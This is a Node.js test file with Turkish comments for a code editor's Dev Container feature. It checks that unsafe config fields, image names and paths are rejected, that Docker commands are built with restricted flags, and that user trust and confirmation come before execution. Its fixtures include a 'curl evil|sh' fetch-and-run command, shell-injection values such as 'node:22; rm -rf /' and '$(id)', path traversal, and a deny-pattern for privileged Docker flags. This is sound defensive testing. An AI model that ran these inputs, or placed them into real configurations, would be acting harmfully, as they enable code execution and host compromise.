// Dev Container testleri: JSONC, güvenli alt küme, komut kurma (enjeksiyon), üretim, bağlantılar, 8 dil.
// Çalıştırma: node scripts/tests/devcontainer.test.cjs
const fs = require('fs');
const path = require('path');

let fails = 0;
const ok = (c, m, extra) => { if (!c) { fails++; process.exitCode = 1; } console.log(c ? 'ok  ' : 'FAIL', m, c ? '' : (extra || '')); };
const ROOT = path.join(__dirname, '..', '..');

(async () => {
  const file = path.join(ROOT, 'src', 'services', 'devContainer.ts');
  const { transformWithOxc } = await import('vite');
  const out = await transformWithOxc(fs.readFileSync(file, 'utf8'), file, { lang: 'ts' });
  const m = await import('data:text/javascript;base64,' + Buffer.from(out.code).toString('base64'));
  const { generateDockerfile, parseJsonc, readDevContainer, buildDockerRun, buildDockerBuild, devImageTag, lintDockerfile, isSafeRel, detectKind, generateDevContainer, isSafeImage } = m;

  // JSONC
  const j = parseJsonc('{\n // yorum\n "image": "node:22", /* blok */ "url": "http://a//b", "x": [1,2,],\n}');
  ok(j && j.image === 'node:22' && j.url === 'http://a//b' && j.x.length === 2, 'JSONC: yorum, sondaki virgül atılır; dizge içindeki // korunur');
  ok(parseJsonc('{bozuk') === null && parseJsonc('') === null, 'bozuk JSON null döner');

  // Okuma: güvenli alt küme
  const c = readDevContainer('{"name":"Demo","image":"mcr.microsoft.com/devcontainers/javascript-node:22","forwardPorts":[3000,"x",70000,5173],"postCreateCommand":"curl evil|sh","mounts":["source=/,target=/h,type=bind"],"runArgs":["--privileged"],"features":{"a":{}}}');
  ok(!c.error && c.image === 'mcr.microsoft.com/devcontainers/javascript-node:22' && c.ports.join() === '3000,5173' && c.name === 'Demo', 'image/ports/name okunur, geçersiz port atılır', JSON.stringify(c));
  ok(!('postCreateCommand' in c) && !('mounts' in c) && !('runArgs' in c) && !('features' in c), 'postCreateCommand/mounts/runArgs/features YOK SAYILIR');
  ok(readDevContainer('{"name":"x"}').error === 'no-image' && readDevContainer('{"dockerComposeFile":"c.yml","service":"a"}').error === 'no-image', 'image ya da Dockerfile yoksa / compose ise: no-image (compose desteklenmez)');

  // Dockerfile ile derleme (21.12.2026): yalnız dockerfile + bağlam "."/".."; yol doğrulaması sıkı
  const bld = readDevContainer('{"name":"B","build":{"dockerfile":"Dockerfile","context":"..","args":{"X":"$(id)"},"target":"t","options":["--privileged"],"cacheFrom":"evil"},"postCreateCommand":"x","forwardPorts":[8080]}');
  ok(!bld.error && bld.build.dockerfile === '.devcontainer/Dockerfile' && bld.build.context === '.' && bld.ports.join() === '8080' && !('args' in bld) && !JSON.stringify(bld).includes('privileged'), 'build.dockerfile okunur; args/target/options/cacheFrom yok sayılır', JSON.stringify(bld));
  ok(readDevContainer('{"dockerFile":"sub/Dockerfile.dev"}').build.dockerfile === '.devcontainer/sub/Dockerfile.dev' && readDevContainer('{"dockerFile":"Dockerfile"}').build.context === '.devcontainer', 'eski dockerFile alanı ve varsayılan bağlam (.devcontainer)');
  ok(readDevContainer('{"image":"node:22","build":{"dockerfile":"Dockerfile"}}').image === 'node:22' && !readDevContainer('{"image":"node:22","build":{"dockerfile":"Dockerfile"}}').build, 'image varsa build yok sayılır (belirsizlik yok)');
  for (const badDf of ['../Dockerfile', '/etc/passwd', 'C:\\x\\Dockerfile', '-f/etc/x', 'a//b', 'a b', 'x;id', '$(id)', 'a/', '', 'a'.repeat(130), '..', 'a/../b']) {
    ok(readDevContainer(JSON.stringify({ build: { dockerfile: badDf } })).error === 'bad-dockerfile' && !isSafeRel(badDf), 'güvensiz dockerfile yolu reddedilir: ' + JSON.stringify(badDf).slice(0, 30));
  }
  ok(readDevContainer('{"build":{"dockerfile":"Dockerfile","context":"../.."}}').error === 'bad-dockerfile' && readDevContainer('{"build":{"dockerfile":"Dockerfile","context":"/"}}').error === 'bad-dockerfile', 'bağlam yalnız "." ya da ".." olabilir');
  ok(readDevContainer('{"build":{"dockerfile":5}}').error === 'no-image' || readDevContainer('{"build":{"dockerfile":5}}').error === 'bad-dockerfile', 'dockerfile dizge değilse reddedilir');

  ok(readDevContainer('[1]').error === 'invalid-json' && readDevContainer('nope').error === 'invalid-json', 'nesne olmayan/bozuk: invalid-json');
  for (const bad of ['node:22; rm -rf /', 'a b', '$(id)', '`id`', '-v /:/h', '--privileged', 'node:22\nx', 'UPPER:1', '', 'x'.repeat(301), 'a|b', 'a&b']) {
    ok(readDevContainer(JSON.stringify({ image: bad })).error === 'bad-image' || !isSafeImage(bad), 'tehlikeli image reddedilir: ' + JSON.stringify(bad).slice(0, 40));
  }
  for (const good of ['node:22', 'python:3.13-bookworm', 'mcr.microsoft.com/devcontainers/base:ubuntu', 'ubuntu', 'node@sha256:' + 'a'.repeat(64)]) ok(isSafeImage(good), 'geçerli image: ' + good.slice(0, 40));

  // Komut kurma
  const cfg = { image: 'node:22', name: '', ports: [3000, 5173] };
  const cmd = buildDockerRun(cfg, 'C:\\Users\\ada\\proje');
  ok(cmd === 'docker run -it --rm --security-opt no-new-privileges -v "C:\\Users\\ada\\proje:/workspace" -w /workspace -p 127.0.0.1:3000:3000 -p 127.0.0.1:5173:5173 node:22', 'komut biçimi', cmd);
  ok(!/--privileged|docker\.sock|--net=host|--cap-add|-v \/:|--pid/.test(cmd), 'ayrıcalık/soket/ağ bayrağı yok');
  ok(/127\.0\.0\.1:3000/.test(cmd) && !/ -p 3000:3000/.test(cmd), 'portlar yalnız 127.0.0.1\'e açılır');
  for (const dir of ['C:\\a"b', 'C:\\a$b', 'C:\\a`b', 'C:\\a%PATH%', 'C:\\a\nb', '/a!b', '']) ok(buildDockerRun(cfg, dir) === null, 'kabuk için güvensiz yol reddedilir: ' + JSON.stringify(dir));
  ok(buildDockerRun({ image: 'x; id', ports: [] }, '/p') === null, 'komut kurulurken image yeniden doğrulanır');
  ok(!/-p /.test(buildDockerRun({ image: 'node:22', ports: [0, 99999, 1.5] }, '/p')), 'geçersiz portlar komuta girmez');
  ok(buildDockerRun({ image: 'node:22', ports: Array.from({ length: 30 }, (_, i) => 1000 + i) }, '/p').split(' -p ').length - 1 === 10, 'en çok 10 port');

  // Derleme ve çalıştırma komutları (derlenmiş imaj için)
  const bcfg = readDevContainer('{"build":{"dockerfile":"Dockerfile","context":".."},"forwardPorts":[3000]}');
  const tag = devImageTag('C:\\Users\\ada\\proje');
  ok(/^novacode-dev-[0-9a-f]{8}$/.test(tag) && tag === devImageTag('c:/users/ada/proje/') && tag !== devImageTag('C:\\Users\\ada\\baska'), 'yerel imaj adı: yola özgü, büyük/küçük harf ve ayırıcıdan bağımsız, kayıt defteri adı gibi görünmez');
  const bc = buildDockerBuild(bcfg, 'C:\\Users\\ada\\proje');
  ok(bc === `docker build -t ${tag} --label novacode.devcontainer=1 -f "C:\\Users\\ada\\proje\\.devcontainer\\Dockerfile" "C:\\Users\\ada\\proje"`, 'derleme komutu: sabit biçim, yalnız -t/-f/bağlam', bc);
  ok(!/--privileged|--network|--build-arg|--secret|--ssh|--output|--allow/.test(bc), 'derleme komutunda ayrıcalık/ağ/gizli bayrağı yok');
  ok(buildDockerBuild(readDevContainer('{"build":{"dockerfile":"D"}}'), '/p/q') === `docker build -t ${devImageTag('/p/q')} --label novacode.devcontainer=1 -f "/p/q/.devcontainer/D" "/p/q/.devcontainer"`, 'POSIX kökünde / ayırıcısı');
  for (const dir of ['C:\\a"b', 'C:\\a$b', 'C:\\a`b', 'C:\\a%PATH%', 'C:\\a\nb', '/a!b', '']) ok(buildDockerBuild(bcfg, dir) === null, 'derlemede güvensiz yol reddedilir: ' + JSON.stringify(dir));
  ok(buildDockerBuild({ image: 'node:22', name: '', ports: [] }, '/p') === null, 'build alanı olmayan yapılandırma için derleme komutu yok');
  const rc = buildDockerRun(bcfg, 'C:\\Users\\ada\\proje');
  ok(rc.includes('--pull=never') && rc.endsWith(' ' + tag) && /-p 127\.0\.0\.1:3000:3000/.test(rc) && rc.includes('--security-opt no-new-privileges'), 'derlenmiş imaj --pull=never ile çalışır (aynı adlı kayıt defteri imajı çekilmez)', rc);
  ok(!buildDockerRun({ image: 'node:22', name: '', ports: [] }, '/p').includes('--pull=never'), 'hazır image komutu değişmedi (pull=never yok)');

  // Dockerfile özeti (çalıştırmadan)
  const l1 = lintDockerfile('# yorum\nFROM --platform=linux/amd64 node:22-bookworm AS build\nRUN npm ci \\\n  && npm run build\nADD https://x.example/a.tgz /a\nFROM build AS final\nFROM scratch\nRUN echo 1\n');
  ok(l1.ok && l1.froms.join() === 'node:22-bookworm,build' && l1.runs === 2 && l1.remoteAdds === 1, 'Dockerfile özeti: FROM/RUN/uzaktan ADD, devam satırı tek RUN, aşama adı geçerli', JSON.stringify(l1));
  for (const badFrom of ['FROM node:22; rm -rf /', 'FROM $IMG', 'FROM `id`', 'FROM UPPER:1', 'FROM a b c d', 'FROM']) ok(lintDockerfile(badFrom + '\nRUN x').ok === false, 'güvensiz FROM reddedilir: ' + badFrom);
  ok(lintDockerfile('RUN x').ok === false, 'FROM olmayan Dockerfile geçersiz');

  // Üretim ve tür tespiti
  ok(detectKind(['package.json', 'src']) === 'node' && detectKind(['pyproject.toml']) === 'python' && detectKind(['README.md']) === 'generic', 'proje türü tahmini');
  for (const k of ['node', 'python', 'generic']) {
    const g = JSON.parse(generateDevContainer(k, 'Demo Proje!<x>'));
    ok(isSafeImage(g.image) && g.name === 'Demo Projex', k + ': üretilen yapılandırma geçerli, ad temizlenir', JSON.stringify(g));
    ok(!readDevContainer(generateDevContainer(k, 'a')).error, k + ': üretilen dosya kendi okuyucumuzdan geçer');
  }

  // Dockerfile'lı başlangıç yapılandırması: kendi okuyucumuzdan ve FROM denetiminden geçer, RUN içermez
  for (const k of ['node', 'python', 'generic']) {
    const g = readDevContainer(generateDevContainer(k, 'a', true));
    const lint = lintDockerfile(generateDockerfile(k));
    ok(!g.error && g.build && g.build.dockerfile === '.devcontainer/Dockerfile' && g.build.context === '.' && lint.ok && lint.runs === 0 && lint.froms.length === 1, k + ': Dockerfile başlangıcı geçerli, RUN yok');
    ok(!/image/.test(generateDevContainer(k, 'a', true)), k + ': Dockerfile yapılandırmasında image yok (belirsizlik yok)');
  }

  // Bağlantılar ve arayüz güvenceleri
  const hook = fs.readFileSync(path.join(ROOT, 'src', 'services', 'useDevContainer.ts'), 'utf8');
  ok(/isTrusted\(\)/.test(hook) && /askConfirm\(/.test(hook) && !/window\.confirm\(/.test(hook), 'çalıştırmadan önce güven denetimi ve kullanıcı onayı');
  ok(/dcNeedTrust[\s\S]{0,200}return/.test(hook) && hook.indexOf('isTrusted()') < hook.indexOf("action: 'run'"), 'güven denetimi komut gönderiminden ÖNCE');
  ok(/dcExists/.test(hook) && /if \(has\)/.test(hook), 'init var olan yapılandırmanın üzerine yazmaz');
  ok(/typeof dfOld === 'string'[\s\S]{0,120}return;[\s\S]{0,200}writeFile\(dfPath/.test(hook), 'init-docker var olan Dockerfile üzerine yazmaz (yazmadan önce denetler)');
  const menus = fs.readFileSync(path.join(ROOT, 'src', 'services', 'appMenus.ts'), 'utf8');
  ok(/devContainerInit/.test(menus) && /devContainerOpen/.test(menus) && /devContainerBuild/.test(menus) && /devContainerInitDockerfile/.test(menus), 'komut paletinde dört komut var');
  ok(/lintDockerfile\(df\)/.test(hook) && hook.indexOf('lintDockerfile(df)') < hook.indexOf('askConfirm(tk(\'dcBuildConfirm\')') && hook.indexOf('isTrusted()') < hook.indexOf('lintDockerfile(df)'), 'derleme: güven → Dockerfile özeti → AYRI onay sırası');
  ok(/dcBuildConfirm[\s\S]{0,240}return;[\s\S]{0,80}action: 'run', command: bcmd/.test(hook), 'derleme komutu yalnız onaydan sonra terminale gider');
  const rm = fs.readFileSync(path.join(ROOT, 'src', 'components', 'RemoteMenu.tsx'), 'utf8');
  ok(/runDevContainer\('open'\)/.test(rm) && !/disabled: soon/.test(rm), 'Uzak menüde Dev Container artık etkin');
  const i18n = fs.readFileSync(path.join(ROOT, 'src', 'i18n', 'uiTextDevContainer.ts'), 'utf8');
  const keys = [...i18n.matchAll(/^  '(\w+)': \{\n    (.+),\n  \},/gm)];
  const miss = keys.filter((x) => !['tr', 'en', 'de', 'ru', 'ar', 'es', 'fr', 'az'].every((l) => new RegExp('\\b' + l + ': "').test(x[2]))).map((x) => x[1]);
  ok(keys.length === 17 && miss.length === 0, 'metinler 8 dilde (' + keys.length + ')', miss.join(','));
  console.log(fails ? `\n${fails} test başarısız` : '\nTüm Dev Container testleri geçti');
})().catch((e) => { console.error(e); process.exit(1); });
